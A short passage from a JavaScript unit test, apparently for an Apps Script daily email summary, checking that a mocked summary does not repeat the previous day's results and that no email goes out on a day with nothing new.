    assert.doesNotMatch(next.htmlBody, /Oakfield/, 'yesterday\'s results are not repeated');
    assert.match(next.htmlBody, /No disputes are waiting/);

    clock += 864e5;
    gas.sent.length = 0;
    assert.equal(gas.context.sendDailySummary(), false);
  });
});
